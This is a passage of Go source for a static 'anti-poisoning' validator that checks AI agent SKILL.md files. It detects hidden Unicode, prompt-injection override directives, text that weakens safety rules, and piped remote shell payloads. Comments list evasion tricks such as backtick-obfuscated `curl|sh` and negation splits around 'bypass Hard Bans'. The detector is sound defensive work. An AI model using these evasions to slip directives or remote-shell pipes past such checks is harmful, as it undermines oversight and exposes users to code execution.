				if wrapperLongFlagTakesArg(curWrapper, tok) {
					for pos < n && (s[pos] == ' ' || s[pos] == '\t' || s[pos] == '\r') {
						pos++
					}
					if _, argEnd, argOK := nextShellWord(s, pos, memo); argOK {
						pos = argEnd
					} else {
						markVisitedFailed()
						return 0, false, false, false
					}
				}
				continue
			}
			if !wrapperFlagsDone && len(tok) >= 2 && tok[0] == '-' && tok[1] != '-' {
				// Exact POSIX getopt left-to-right walk over short-flag cluster, stopping
				// at the first arg-taking option (attached arg vs next-word arg).
				for j := 1; j < len(tok); j++ {
					opt := tok[j]
					if curWrapper == "env" && opt == 'S' {
						var splitArg string
						if j+1 < len(tok) {
							splitArg = tok[j+1:]
						} else {
							for pos < n && (s[pos] == ' ' || s[pos] == '\t' || s[pos] == '\r') {
								pos++
							}
							var argEnd int
							var argOK bool
							splitArg, argEnd, argOK = nextShellWord(s, pos, memo)
							if !argOK {
								markVisitedFailed()
								return 0, false, false, false
							}
							pos = argEnd
						}
						matched, onlyEnv, endedDD := parsePostPipeEnvSplit(splitArg, depth+1)
						if matched {
							return pos, true, false, false
						}
						if onlyEnv {
							wrapperFlagsDone = wrapperFlagsDone || endedDD
							break
						}
						markVisitedFailed()
						return 0, false, false, false
					}
					if wrapperShortFlagTakesArg(curWrapper, opt) {
						if j+1 == len(tok) {
							for pos < n && (s[pos] == ' ' || s[pos] == '\t' || s[pos] == '\r') {
								pos++
							}
							if _, argEnd, argOK := nextShellWord(s, pos, memo); argOK {
								pos = argEnd
							} else {
								markVisitedFailed()
								return 0, false, false, false
							}
						}
						break
					}
				}
				continue
			}
			if wrapperPosArgs > 0 {
				wrapperPosArgs--
				continue
			}
			if (curWrapper == "env" || curWrapper == "sudo") && isShellEnvAssignment(tok) {
				continue
			}
			// Reached the wrapped command token.
			state = stageStart
			curWrapper = ""
			wrapperFlagsDone = false
		}

		base := strings.TrimRight(shellCmdBaseName(tok), ".,:!?")
		if isPOSIXShellName(base) {
			return pos, true, false, false
		}
		if isShellWrapperName(base) {
			state = stageWrapperArgs
			curWrapper = base
			wrapperFlagsDone = false
			if base == "timeout" {
				wrapperPosArgs = 1
			} else {
				wrapperPosArgs = 0
			}
			continue
		}
		markVisitedFailed()
		return 0, false, false, false
	}
	if startAsEnv && state == stageWrapperArgs && curWrapper == "env" {
		return pos, false, true, wrapperFlagsDone
	}
	markVisitedFailed()
	return 0, false, false, false
}

func isEnvAssignPrefixInSlice(s string, start, end int) bool {
	if start >= end {
		return false
	}
	first := s[start]
	if !((first >= 'a' && first <= 'z') || (first >= 'A' && first <= 'Z') || first == '_') {
		return false
	}
	for i := start + 1; i < end; i++ {
		c := s[i]
		if c == '=' {
			return true
		}
		if !((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') || c == '_') {
			return false
		}
	}
	return false
}

func nextShellWord(s string, pos int, memo *shellStageMemo) (string, int, bool) {
	n := len(s)
	if pos >= n {
		return "", pos, false
	}
	wordStart := pos
	var b strings.Builder
	var zeroPositions []int
	started := false
	for pos < n {
		ch := s[pos]
		if ch == ' ' || ch == '\t' || ch == '\r' || ch == '\n' || ch == '\f' ||
			ch == ';' || ch == '|' || ch == '&' || ch == '<' || ch == '>' || ch == '(' || ch == ')' {
			break
		}
		if memo != nil && pos-wordStart >= 64 {
			if len(zeroPositions) == 0 {
				zeroPositions = append(zeroPositions, wordStart)
			}
			zeroPositions = append(zeroPositions, pos)
		}
		started = true
		switch ch {
		case '\'':
			pos++
			for pos < n && s[pos] != '\'' {
				if s[pos] == '\n' {
					return b.String(), pos, started
				}
				b.WriteByte(s[pos])
				pos++
			}
			if pos < n && s[pos] == '\'' {
				pos++
			}
		case '"':
			pos++
			for pos < n && s[pos] != '"' {
				if s[pos] == '\n' {
					return b.String(), pos, started
				}
				if s[pos] == '\\' && pos+1 < n && s[pos+1] != '\n' {
					b.WriteByte(s[pos+1])
					pos += 2
					continue
				}
				b.WriteByte(s[pos])
				pos++
			}
			if pos < n && s[pos] == '"' {
				pos++
			}
		case '\\':
			if pos+1 < n && s[pos+1] != '\n' {
				b.WriteByte(s[pos+1])
				pos += 2
			} else {
				pos++
			}
		default:
			b.WriteByte(ch)
			pos++
		}
	}
	if memo != nil && len(zeroPositions) > 0 {
		if memo.wordEndMemo == nil {
			memo.wordEndMemo = make([]int, n)
		}
		// Record all quote-parity-0 positions (including early offsets [wordStart, wordStart+64)
		// by walking the short prefix once) so subsequent anchors inside this long word jump in O(1).
		wordEnd := pos
		for p := wordStart; p < wordEnd && p < wordStart+64; {
			if s[p] == '\'' || s[p] == '"' {
				break
			}
			memo.wordEndMemo[p] = wordEnd + 1
			if s[p] == '\\' && p+1 < wordEnd {
				p += 2
				continue
			}
			p++
		}
		for _, p := range zeroPositions {
			memo.wordEndMemo[p] = wordEnd + 1
		}
	}
	return b.String(), pos, started
}

func isShellEnvAssignment(tok string) bool {
	eq := strings.IndexByte(tok, '=')
	if eq <= 0 {
		return false
	}
	first := tok[0]
	if !((first >= 'a' && first <= 'z') || (first >= 'A' && first <= 'Z') || first == '_') {
		return false
	}
	for i := 1; i < eq; i++ {
		c := tok[i]
		if !((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') || c == '_') {
			return false
		}
	}
	return true
}

func shellCmdBaseName(tok string) string {
	if slash := strings.LastIndexByte(tok, '/'); slash >= 0 {
		tok = tok[slash+1:]
	}
	return strings.ToLower(tok)
}

func isPOSIXShellName(base string) bool {
	switch base {
	case "sh", "bash", "zsh", "dash", "ash", "ksh":
		return true
	default:
		return false
	}
}

func isShellWrapperName(base string) bool {
	switch base {
	case "sudo", "env", "command", "exec", "nohup", "doas", "nice", "timeout", "stdbuf", "setsid":
		return true
	default:
		return false
	}
}

func wrapperShortFlagTakesArg(wrapper string, opt byte) bool {
	switch wrapper {
	case "sudo":
		switch opt {
		case 'u', 'g', 'C', 'D', 'R', 'T', 'h', 'p', 'r', 't', 'U':
			return true
		}
	case "env":
		return opt == 'u' || opt == 'C'
	case "doas":
		return opt == 'u' || opt == 'C'
	case "nice":
		return opt == 'n'
	case "timeout":
		return opt == 'k' || opt == 's'
	case "stdbuf":
		return opt == 'i' || opt == 'o' || opt == 'e'
	case "exec":
		return opt == 'a'
	}
	return false
}

func wrapperLongFlagTakesArg(wrapper, flag string) bool {
	switch wrapper {
	case "sudo":
		switch flag {
		case "--user", "--group", "--chdir", "--host", "--prompt":
			return true
		}
	case "env":
		return flag == "--unset" || flag == "--chdir"
	case "nice":
		return flag == "--adjustment"
	case "timeout":
		return flag == "--kill-after" || flag == "--signal"
	case "stdbuf":
		return flag == "--input" || flag == "--output" || flag == "--error"
	}
	return false
}

// validateAntiPoisoning implements Gate E: a deterministic, strictly linear-time
// static defense-in-depth guardrail against hidden Unicode spoofing, prompt
// injection, Hard Ban / safety-guard weakening, and piped remote shell payloads
// in tailored SKILL.md files. It is designed as a fast static safety net that
// complements human/PR review for repo-stored skills rather than a full POSIX
// shell interpreter or semantic NLP firewall.
func validateAntiPoisoning(
	content string,
	allLines []string,
	bodyStartLine int,
	bodyLineInFence []bool,
	bodyLineSection []string,
	decodedFrontmatterValues []string,
	isReadOnlyDomain bool,
	addErr func(code, section, msg string),
) {
	// E1: Hidden Unicode obfuscation check on raw content + decoded frontmatter scalars.
	uFlags := scanHiddenPoisonUnicode(content, true)
	for _, dv := range decodedFrontmatterValues {
		df := scanHiddenPoisonUnicode(dv, false)
		uFlags.bidi = uFlags.bidi || df.bidi
		uFlags.zw = uFlags.zw || df.zw
		uFlags.tag = uFlags.tag || df.tag
	}
	if uFlags.bidi {
		addErr("hidden_unicode", "", "hidden Unicode bidirectional control character detected (anti-spoofing guard)")
	}
	if uFlags.zw {
		addErr("hidden_unicode", "", "hidden invisible, zero-width, soft-hyphen, or mid-file BOM Unicode character detected")
	}
	if uFlags.tag {
		addErr("hidden_unicode", "", "hidden Unicode Tag or supplemental variation selector character detected")
	}

	// Shared comment-aware rule scanner used across Gate E2, stripped-comment
	// worklist, Gate E3 direct scans, and Gate E3 backtick transforms so
	// comment-stripped bodies and comment-boundary straddles compose uniformly.
	reportedComment := false
	matchesRuleOnNorm := func(nr antiPoisonNormResult, rule antiPoisonRule, sec string, disableNeg, fenced bool) bool {
		if nr.intact != "" && hasUnnegatedRuleMatchVariants(nr.intact, nr.stripped, rule, sec, disableNeg, fenced) {
			return true
		}
		for _, view := range nr.straddleViews {
			if hasUnnegatedRuleMatchStraddle(view, rule, disableNeg, fenced) {
				return true
			}
		}
		return false
	}
	scanStrippedComments := func(bodies []string) {
		if len(bodies) == 0 || reportedComment {
			return
		}
		queue := make([]string, 0, len(bodies))
		queue = append(queue, bodies...)
		for len(queue) > 0 && !reportedComment {
			body := queue[0]
			queue = queue[1:]
			nr := normalizeForAntiPoisonDetailed(body, false)
			if len(nr.strippedComments) > 0 {
				queue = append(queue, nr.strippedComments...)
			}
			if nr.intact == "" && len(nr.straddleViews) == 0 {
				continue
			}
			for _, rule := range antiPoisonRules {
				if rule.readOnlyOnly && !isReadOnlyDomain {
					continue
				}
				if matchesRuleOnNorm(nr, rule, "", true, false) {
					reportedComment = true
					addErr("poisoned_comment", "", "HTML comment contains override or anti-weakening poisoning directive: "+rule.message)
					break
				}
			}
		}
	}

	// E2: Inspect ALL HTML comments (closed and unclosed trailing) line-by-line AND collapsed.
	for _, commentBody := range extractAllHTMLComments(content) {
		if reportedComment {
			break
		}
		commentLines := splitFrontmatterLines(commentBody)
		candidates := make([]string, 0, len(commentLines)+2)
		candidates = append(candidates, commentLines...)
		if len(commentLines) > 1 {
			joined := strings.Join(commentLines, " ")
			candidates = append(candidates, joined)
			strippedLines := make([]string, 0, len(commentLines))
			for _, cl := range commentLines {
				t := strings.TrimLeft(cl, " \t")
				for strings.HasPrefix(t, ">") {
					t = strings.TrimLeft(t[1:], " \t")
				}
				t = listItemLeadRE.ReplaceAllString(t, "")
				strippedLines = append(strippedLines, t)
			}
			if strippedJoined := strings.Join(strippedLines, " "); strippedJoined != joined {
				candidates = append(candidates, strippedJoined)
			}
		}
		for _, cand := range candidates {
			if reportedComment {
				break
			}
			nr := normalizeForAntiPoisonDetailed(cand, false)
			// Scan any nested synthesized comments (e.g. BMP-VS / fullwidth inner comments)
			// BEFORE checking nr.intact == "" so comment-only candidates cannot erase payloads.
			scanStrippedComments(nr.strippedComments)
			if reportedComment {
				break
			}
			if nr.intact == "" && len(nr.straddleViews) == 0 {
				continue
			}
			for _, rule := range antiPoisonRules {
				if rule.readOnlyOnly && !isReadOnlyDomain {
					continue
				}
				if matchesRuleOnNorm(nr, rule, "", true, false) {
					reportedComment = true
					addErr("poisoned_comment", "", "HTML comment contains override or anti-weakening poisoning directive: "+rule.message)
					break
				}
			}
		}
	}

	// E3: Negation-aware scan across physical lines, wrapped logical blocks, and decoded frontmatter scalars.
	reportedRule := make([]bool, len(antiPoisonRules))
	scanNormalized := func(nr antiPoisonNormResult, sec string, disableNeg, fenced bool) {
		scanStrippedComments(nr.strippedComments)
		if nr.intact == "" && len(nr.straddleViews) == 0 {
			return
		}
		for rIdx, rule := range antiPoisonRules {
			if reportedRule[rIdx] || (rule.readOnlyOnly && !isReadOnlyDomain) {
				continue
			}
			if matchesRuleOnNorm(nr, rule, sec, disableNeg, fenced) {
				reportedRule[rIdx] = true
				addErr(rule.code, sec, rule.message)
			}
		}
	}
	scanCandidate := func(rawText, sec string, disableNegation, isFencedBlock bool) {
		if strings.TrimSpace(rawText) == "" {
			return
		}
		folded := foldPoisonRunes(rawText, isFencedBlock)
		nr := normalizeFoldedForAntiPoisonDetailed(folded, isFencedBlock)
		effDisableNegation := disableNegation || (isFencedBlock && nr.crossLineObfuscated)
		hasBacktick := strings.IndexByte(folded, '`') >= 0
		if hasBacktick {
			if isFencedBlock {
				// Inside fenced code blocks, keep the shell-comment exemption strictly
				// on unfolded ASCII-space/tab-trimmed rawText so non-ASCII whitespace
				// (e.g. U+00A0 NBSP) or fullwidth `＃` / `／` cannot spoof `#` / `//`.
				trimmed := strings.TrimLeft(rawText, " \t")
				if !strings.HasPrefix(trimmed, "#") && !strings.HasPrefix(trimmed, "//") {
					effDisableNegation = true
				}
			} else if hasProseShellExecLead(folded) || hasBacktickInsideDoubleQuotes(folded) {
				effDisableNegation = true
			}
		}
		scanNormalized(nr, sec, effDisableNegation, isFencedBlock)
		// On lines containing closed backtick spans (`...`), ALWAYS run backtick
		// transforms on `folded` (closing fullwidth `\uFF3C`/`\uFF40`/`\uFF02` and
		// BMP-VS `\uFE00` desyncs) even when comment stripping emptied nr.intact:
		// - In prose:
		//   (1) blank closed backtick spans to `" "` so a negation cue trapped inside
		//       backticks cannot negate a directive outside backticks;
		//   (2) isolate closed spans containing standalone negation cues by appending `"; "`
		//       after the closing backtick so dual-backtick splits cannot self-negate.
		// - In non-comment fenced code: collapse POSIX shell single-backtick substitutions
		//   BOTH outside closed comments AND independently inside each closed comment body
		//   while preserving comment boundaries.
		if hasBacktick {
			if !isFencedBlock && !effDisableNegation {
				if outsideText, changed := replaceClosedBacktickSpans(folded, " "); changed {
					scanNormalized(normalizeFoldedForAntiPoisonDetailed(outsideText, false), sec, false, false)
				}
				if isolatedText, changed := isolateBacktickSpanNegations(folded); changed {
					scanNormalized(normalizeFoldedForAntiPoisonDetailed(isolatedText, false), sec, false, false)
				}
			} else if isFencedBlock && effDisableNegation {
				if collapsedText, changed := collapseFencedBackticksPreservingComments(folded); changed {
					scanNormalized(normalizeFoldedForAntiPoisonDetailed(collapsedText, true), sec, true, true)
				}
			}
		}
	}

	for i, rawLine := range allLines {
		// Strip any literal form-feed byte so untrusted `\f` on a single physical
		// line can never masquerade as a synthetic fenced line separator.
		if strings.IndexByte(rawLine, '\f') >= 0 {
			rawLine = strings.ReplaceAll(rawLine, "\f", " ")
		}
		sec := ""
		inFence := false
		if i >= bodyStartLine {
			bi := i - bodyStartLine
			if bi < len(bodyLineSection) {
				sec = bodyLineSection[bi]
			}
			if bi < len(bodyLineInFence) {
				inFence = bodyLineInFence[bi]
			}
		}
		scanCandidate(rawLine, sec, false, inFence)
	}

	for _, blk := range buildLogicalWrappedBlocks(allLines, bodyStartLine, bodyLineInFence, bodyLineSection) {
		// Inside multi-line fenced code blocks, physical lines are separated by synthetic '\f'
		// (cutting off cross-line negation via hardClauseBoundaryRE while disabling negation
		// whenever a matched payload spans '\f', a `\`-continuation chain is active, or
		// cross-line HTML/link obfuscation stripped a '\f').
		scanCandidate(blk.text, blk.section, blk.disableNegation, blk.inFence)
	}

	for _, dv := range decodedFrontmatterValues {
		dvLines := splitFrontmatterLines(dv)
		for _, l := range dvLines {
			scanCandidate(l, "", false, false)
		}
		if len(dvLines) > 1 {
			scanCandidate(strings.Join(dvLines, " "), "", false, false)
		}
	}
}

func foldPoisonRunes(input string, keepFormFeed bool) string {
	var b strings.Builder
	b.Grow(len(input))
	for _, r := range input {
		// Strip BMP variation selectors and invisible/bidi/tag/soft-hyphen obfuscation runes.
		switch {
		case r == '\f' && keepFormFeed:
			b.WriteByte('\f')
		case (r >= 0xFE00 && r <= 0xFE0F) ||
			r == 0x00AD || r == 0x034F || r == 0x180E ||
			(r >= 0x200B && r <= 0x200F) || r == 0x061C ||
			(r >= 0x202A && r <= 0x202E) ||
			(r >= 0x2060 && r <= 0x2069) ||
			r == 0xFEFF ||
			(r >= 0xE0000 && r <= 0xE01EF):
			continue
		case r >= 0xFF01 && r <= 0xFF5E:
			// Fold Fullwidth ASCII (U+FF01..U+FF5E -> ASCII).
			b.WriteByte(byte(r - 0xFEE0))
		case unicode.IsSpace(r):
			// Normalize all Unicode whitespace (NBSP, thin space, ideographic space, tabs) to ASCII space.
			b.WriteByte(' ')
		default:
			b.WriteRune(r)
		}
	}
	return b.String()
}

// hasProseShellExecLead strips any sequence of Markdown blockquote (`>`) and
// list-item (`-`, `*`, `+`, `1.`, `1)`) prefixes in O(N) and tests whether the
// remaining prose line starts with a shell command (`:`, `echo`, `printf`,
// `true`, or `VAR=...`) that executes backtick command substitutions.
func hasProseShellExecLead(s string) bool {
	i := 0
	n := len(s)
	for i < n {
		for i < n && (s[i] == ' ' || s[i] == '\t') {
			i++
		}
		if i >= n {
			return false
		}
		if s[i] == '>' {
			i++
			continue
		}
		if (s[i] == '-' || s[i] == '*' || s[i] == '+') && i+1 < n && (s[i+1] == ' ' || s[i+1] == '\t') {
			i += 2
			continue
		}
		if s[i] >= '0' && s[i] <= '9' {
			j := i
			for j < n && s[j] >= '0' && s[j] <= '9' {
				j++
			}
			if j+1 < n && (s[j] == '.' || s[j] == ')') && (s[j+1] == ' ' || s[j+1] == '\t') {
				i = j + 2
				continue
			}
		}
		break
	}
	return proseShellExecCmdRE.MatchString(s[i:])
}

type backtickRun struct {
	start  int
	end    int
	length int
}

type closedBacktickSpan struct {
	start      int
	innerStart int
	innerEnd   int
	end        int
}

// indexBacktickRuns collects all contiguous backtick runs in s and groups their
// indices by run length in a single O(N) pass.
func indexBacktickRuns(s string) ([]backtickRun, map[int][]int) {
	var runs []backtickRun
	var byLen map[int][]int
	n := len(s)
	for i := 0; i < n; {
		if s[i] != '`' {
			i++
			continue
		}
		j := i + 1
		for j < n && s[j] == '`' {
			j++
		}
		runLen := j - i
		idx := len(runs)
		runs = append(runs, backtickRun{start: i, end: j, length: runLen})
		if byLen == nil {
			byLen = make(map[int][]int)
		}
		byLen[runLen] = append(byLen[runLen], idx)
		i = j
	}
	return runs, byLen
}

// findClosedBacktickSpans locates all closed CommonMark inline code spans in
// strict O(N) time (even on 32 KiB of distinct unmatched backtick run lengths),
// honoring both S5-F1 comment-precedence (skipping closed `<!-- ... -->` HTML
// comments outside already-opened code spans) and CommonMark §2.4 backslash-
// escaped opening backticks (§6.1 literal backslashes inside opened spans).
func findClosedBacktickSpans(s string) []closedBacktickSpan {
	if strings.IndexByte(s, '`') < 0 {
		return nil
	}
	runs, byLen := indexBacktickRuns(s)
	if len(runs) < 2 {
		return nil
	}
	cursor := make(map[int]int, len(byLen))
	var spans []closedBacktickSpan
	hasOpen := strings.Contains(s, "<!--")
	nextOpen := -1
	pos := 0
	for ri := 0; ri < len(runs); {
		if hasOpen {
			skippedComment := false
			for hasOpen && ri < len(runs) {
				if nextOpen < pos {
					rel := strings.Index(s[pos:], "<!--")
					if rel < 0 {
						hasOpen = false
						break
					}
					nextOpen = pos + rel
				}
				if nextOpen >= runs[ri].start {
					break
				}
				endRel := strings.Index(s[nextOpen+4:], "-->")
				if endRel < 0 {
					hasOpen = false
					break
				}
				pos = nextOpen + 4 + endRel + 3
				for ri < len(runs) && runs[ri].start < pos {
					ri++
				}
				skippedComment = true
			}
			if skippedComment {
				continue
			}
		}
		if ri >= len(runs) {
			break
		}
		r := runs[ri]
		effStart, effLen := r.start, r.length
		if isBacktickEscaped(s, r.start) {
			if r.length == 1 {
				pos = r.end
				ri++
				continue
			}
			// CommonMark §2.4: backslash escapes only the first backtick;
			// remaining backticks form an unescaped opening run of length r.length-1.
			effStart = r.start + 1
			effLen = r.length - 1
		}
		list := byLen[effLen]
		c := cursor[effLen]
		for c < len(list) && list[c] <= ri {
			c++
		}
		cursor[effLen] = c
		if c < len(list) {
			closeIdx := list[c]
			cr := runs[closeIdx]
			spans = append(spans, closedBacktickSpan{
				start:      effStart,
				innerStart: r.end,
				innerEnd:   cr.start,
				end:        cr.end,
			})
			pos = cr.end
			ri = closeIdx + 1
			continue
		}
		pos = r.end
		ri++
	}
	return spans
}

// hasBacktickInsideDoubleQuotes reports whether a backtick appears inside an
// unescaped double-quoted string (POSIX shell evaluates backtick command
// substitutions inside "..."), skipping closed `<!-- ... -->` HTML comments and
// closed CommonMark inline code spans outside double quotes in strict O(N) time
// so literal quotes/backticks inside comments or code spans never corrupt state.
func hasBacktickInsideDoubleQuotes(s string) bool {
	if strings.IndexByte(s, '`') < 0 || strings.IndexByte(s, '"') < 0 {
		return false
	}
	runs, byLen := indexBacktickRuns(s)
	cursor := make(map[int]int, len(byLen))
	runPos := 0
	inDouble := false
	hasOpen := strings.Contains(s, "<!--")
	nextOpen := -1
	n := len(s)
	for i := 0; i < n; i++ {
		if !inDouble && hasOpen {
			if nextOpen < i {
				rel := strings.Index(s[i:], "<!--")
				if rel < 0 {
					hasOpen = false
				} else {
					nextOpen = i + rel
				}
			}
			if hasOpen && i == nextOpen {
				endRel := strings.Index(s[i+4:], "-->")
				if endRel >= 0 {
					i = i + 4 + endRel + 3 - 1
					continue
				}
				hasOpen = false
			}
		}
		ch := s[i]
		if ch == '\\' && i+1 < n {
			i++
			continue
		}
		if ch == '"' {
			inDouble = !inDouble
			continue
		}
		if ch == '`' {
			if inDouble {
				return true
			}
			for runPos < len(runs) && runs[runPos].end <= i {
				runPos++
			}
			if runPos < len(runs) && i >= runs[runPos].start && i < runs[runPos].end {
				r := runs[runPos]
				effLen := r.end - i
				list := byLen[effLen]
				c := cursor[effLen]
				for c < len(list) && list[c] <= runPos {
					c++
				}
				cursor[effLen] = c
				if c < len(list) {
					closeIdx := list[c]
					i = runs[closeIdx].end - 1
					runPos = closeIdx + 1
				} else {
					i = r.end - 1
					runPos++
				}
			}
		}
	}
	return false
}

// replaceClosedBacktickSpans replaces every closed inline code span (`...`)
// with repl in strict O(N) time (e.g. " " in prose to remove inner negations
// without fusing adjacent words, or "" in fenced shell to reconstruct
// `cur\`echo\`l` obfuscations).
func replaceClosedBacktickSpans(s, repl string) (string, bool) {
	spans := findClosedBacktickSpans(s)
	if len(spans) == 0 {
		return s, false
	}
	var b strings.Builder
	b.Grow(len(s))
	written := 0
	for _, sp := range spans {
		b.WriteString(s[written:sp.start])
		b.WriteString(repl)
		written = sp.end
	}
	b.WriteString(s[written:])
	return b.String(), true
}

func hasBacktickSpanNegationCue(inner, afterSpan string) bool {
	inIntact, inStripped, _ := normalizeForAntiPoison(inner, false)
	if inIntact == "" {
		return false
	}
	afterNormLoaded := false
	var afterIntact, afterStripped string
	afterStartsWith := func(re *regexp.Regexp) bool {
		if afterSpan == "" {
			return false
		}
		if !afterNormLoaded {
			afterIntact, afterStripped, _ = normalizeForAntiPoison(afterSpan, false)
			afterNormLoaded = true
		}
		if afterIntact != "" && re.MatchString(afterIntact) {
			return true
		}
		return afterStripped != "" && afterStripped != afterIntact && re.MatchString(afterStripped)
	}
	check := func(txt string) bool {
		scrubbed := strings.TrimSpace(falseNegationRE.ReplaceAllString(txt, " "))
		if scrubbed == "" {
			return false
		}
		if _, _, ok := lastStandaloneSpan(scrubbed, adverbialNegationRE); ok {
			return true
		}
		if _, _, ok := lastStandaloneSpan(scrubbed, transitiveNegationRE); ok {
			return true
		}
		if _, _, ok := lastStandaloneSpan(scrubbed, backtickExtraNegationRE); ok {
			return true
		}
		// Only isolate split multi-word transitive cues (`guard` `against`, `scan` `for`)
		// when the bounded lookahead after the closing backtick supplies the matching preposition.
		if _, _, ok := lastStandaloneSpan(scrubbed, backtickAgainstLeadVerbRE); ok && afterStartsWith(backtickAgainstFollowRE) {
			return true
		}
		if _, _, ok := lastStandaloneSpan(scrubbed, backtickForLeadVerbRE); ok && afterStartsWith(backtickForFollowRE) {
			return true
		}
		return false
	}
	if check(inIntact) {
		return true
	}
	return inStripped != "" && inStripped != inIntact && check(inStripped)
}

// isolateBacktickSpanNegations preserves every closed inline code span verbatim
// and appends `"; "` immediately after any span whose normalized interior
// contains a standalone negation cue. This prevents dual-backtick prose splits
// (`\`echo never\` \`curl|sh\``, `\`do\` \`not\` \`bypass Hard Bans\``,
// `\`ne&#118;er\` \`bypass Hard Bans\``, `\`guard\` \`against\` \`bypassing Hard Bans\``)
// from self-negating across separate code spans while preserving single-span examples
// (`\`# Never run git push --force\``), noun spans (`\`Hard Bans\``, `\`secret scan\``,
// `\`safety guard\``), and identifier spans (`\`git.blocked_staged_globs\``, `\`--no-verify\``).
func isolateBacktickSpanNegations(s string) (string, bool) {
	spans := findClosedBacktickSpans(s)
	if len(spans) == 0 {
		return s, false
	}
	var b strings.Builder
	written := 0
	changed := false
	n := len(s)
	for _, sp := range spans {
		lookEnd := sp.end + 64
		if lookEnd > n {
			lookEnd = n
		}
		for lookEnd < n && !utf8.RuneStart(s[lookEnd]) {
			lookEnd++
		}
		if !hasBacktickSpanNegationCue(s[sp.innerStart:sp.innerEnd], s[sp.end:lookEnd]) {
			continue
		}
		if !changed {
			b.Grow(len(s) + 16)
			changed = true
		}
		b.WriteString(s[written:sp.end])
		b.WriteString("; ")
		written = sp.end
	}
	if !changed {
		return s, false
	}
	b.WriteString(s[written:])
	return b.String(), true
}

// unwrapMarkdownInlineLinks replaces CommonMark inline links and images
// (`[label](dest)` and `![alt](dest)`) with their label/alt text in strict O(N)
// worst-case time with no destination-length bypass cap. Supports empty labels
// (`[]()`, `![]()`), arbitrary-length destinations, balanced parentheses inside
// destinations, backslash escapes (`\)`, `\\`), angle-bracket `<...>` destinations,
// and optional CommonMark titles (`"..."`, `'...'`, `(...)`). Also reports
// whether any stripped link destination/syntax contained '\f'.
func unwrapMarkdownInlineLinks(s string) (string, bool) {
	const maxLabelBytes = 200
	lastCloseParen := strings.LastIndexByte(s, ')')
	if lastCloseParen < 0 {
		return s, false
	}
	n := len(s)
	var b strings.Builder
	matchedAny := false
	written := 0
	strippedFormFeed := false

	// Lazily-allocated failure memoization guaranteeing strict O(N) worst-case time
	// even on adversarial repeated `[a](` / `[a](<` / `[a]( "` inputs.
	var deadOpen []bool
	var openStack []int
	noAngleUntil := -1
	noDoubleQuoteUntil := -1
	noSingleQuoteUntil := -1
	noParenTitleUntil := -1

	markDead := func(stack []int) {
		if deadOpen == nil {
			deadOpen = make([]bool, n)
		}
		for _, p := range stack {
			deadOpen[p] = true
		}
	}

	i := 0
	for i < n {
		startIdx := i
		bracketIdx := i
		if s[i] == '!' {
			if i+1 >= n || s[i+1] != '[' {
				i++
				continue
			}
			bracketIdx = i + 1
		} else if s[i] != '[' {
			i++
			continue
		}

		labelStart := bracketIdx + 1
		labelEnd := -1
		limit := labelStart + maxLabelBytes
		if limit > n {
			limit = n
		}
		for j := labelStart; j < limit; j++ {
			ch := s[j]
			if ch == ']' {
				if j >= labelStart {
					labelEnd = j
				}
				break
			}
			if ch == '[' || ch == '\n' {
				break
			}
		}
		openParen := labelEnd + 1
		if labelEnd < 0 || openParen >= n || s[openParen] != '(' || openParen > lastCloseParen {
			i++
			continue
		}
		if deadOpen != nil && deadOpen[openParen] {
			i++
			continue
		}

		// Parse CommonMark §6.3 inline link destination + optional title starting after '('.
		k := openParen + 1
		for k < n && (s[k] == ' ' || s[k] == '\t' || s[k] == '\f') {
			k++
		}
		closeIdx := -1
		needTitleOrClose := false
		failed := false

		if k < n && s[k] == ')' {
			closeIdx = k
		} else if k < n && s[k] == '<' {
			// Angle-bracket destination `<...>`.
			if k < noAngleUntil {
				failed = true
			} else {
				k++
				closedAngle := false
				for ; k < n; k++ {
					ch := s[k]
					if ch == '\n' || ch == '<' {
						break
					}
					if ch == '\\' && k+1 < n && s[k+1] != '\n' {
						k++
						continue
					}
					if ch == '>' {
						closedAngle = true
						k++
						break
					}
				}
				if closedAngle {
					needTitleOrClose = true
				} else {
					if k > noAngleUntil && (k >= n || s[k] == '\n') {
						noAngleUntil = k
					}
					failed = true
				}
			}
		} else {
			// Bare destination (no unescaped spaces/tabs/\f/\n, balanced `(...)`).
			openStack = append(openStack[:0], openParen)
			for ; k < n; k++ {
				ch := s[k]
				if ch == '\n' {
					markDead(openStack)
					failed = true
					break
				}
				if ch == ' ' || ch == '\t' || ch == '\f' {
					if len(openStack) == 1 {
						needTitleOrClose = true
					} else {
						markDead(openStack)
						failed = true
					}
					break
				}
				if ch == '\\' && k+1 < n && s[k+1] != '\n' {
					k++
					continue
				}
				if ch == '(' {
					openStack = append(openStack, k)
				} else if ch == ')' {
					if len(openStack) == 1 {
						closeIdx = k
						break
					}
					openStack = openStack[:len(openStack)-1]
				}
			}
			if closeIdx < 0 && !needTitleOrClose && !failed {
				markDead(openStack)
				failed = true
			}
		}

		if needTitleOrClose && !failed {
			for k < n && (s[k] == ' ' || s[k] == '\t' || s[k] == '\f') {
				k++
			}
			if k < n && s[k] == ')' {
				closeIdx = k
			} else if k < n && (s[k] == '"' || s[k] == '\'' || s[k] == '(') {
				delim := s[k]
				closeDelim := delim
				if delim == '(' {
					closeDelim = ')'
				}
				skipQuote := (delim == '"' && k < noDoubleQuoteUntil) ||
					(delim == '\'' && k < noSingleQuoteUntil) ||
					(delim == '(' && k < noParenTitleUntil)
				if !skipQuote {
					k++
					closedTitle := false
					for ; k < n; k++ {
						ch := s[k]
						if ch == '\n' || (delim == '(' && ch == '(') {
							break
						}
						if ch == '\\' && k+1 < n && s[k+1] != '\n' {
							k++
							continue
						}
						if ch == closeDelim {
							closedTitle = true
							k++
							break
						}
					}
					if closedTitle {
						for k < n && (s[k] == ' ' || s[k] == '\t' || s[k] == '\f') {
							k++
						}
						if k < n && s[k] == ')' {
							closeIdx = k
						}
					} else if k >= n || s[k] == '\n' {
						switch delim {
						case '"':
							if k > noDoubleQuoteUntil {
								noDoubleQuoteUntil = k
							}
						case '\'':
							if k > noSingleQuoteUntil {
								noSingleQuoteUntil = k
							}
						case '(':
							if k > noParenTitleUntil {
								noParenTitleUntil = k
							}
						}
					}
				}
			}
		}

		if closeIdx >= 0 {
			if strings.IndexByte(s[labelEnd:closeIdx+1], '\f') >= 0 {
				strippedFormFeed = true
			}
			if !matchedAny {
				b.Grow(n)
				matchedAny = true
			}
			b.WriteString(s[written:startIdx])
			b.WriteString(s[labelStart:labelEnd])
			written = closeIdx + 1
			i = closeIdx + 1
			continue
		}
		i++
	}
	if !matchedAny {
		return s, false
	}
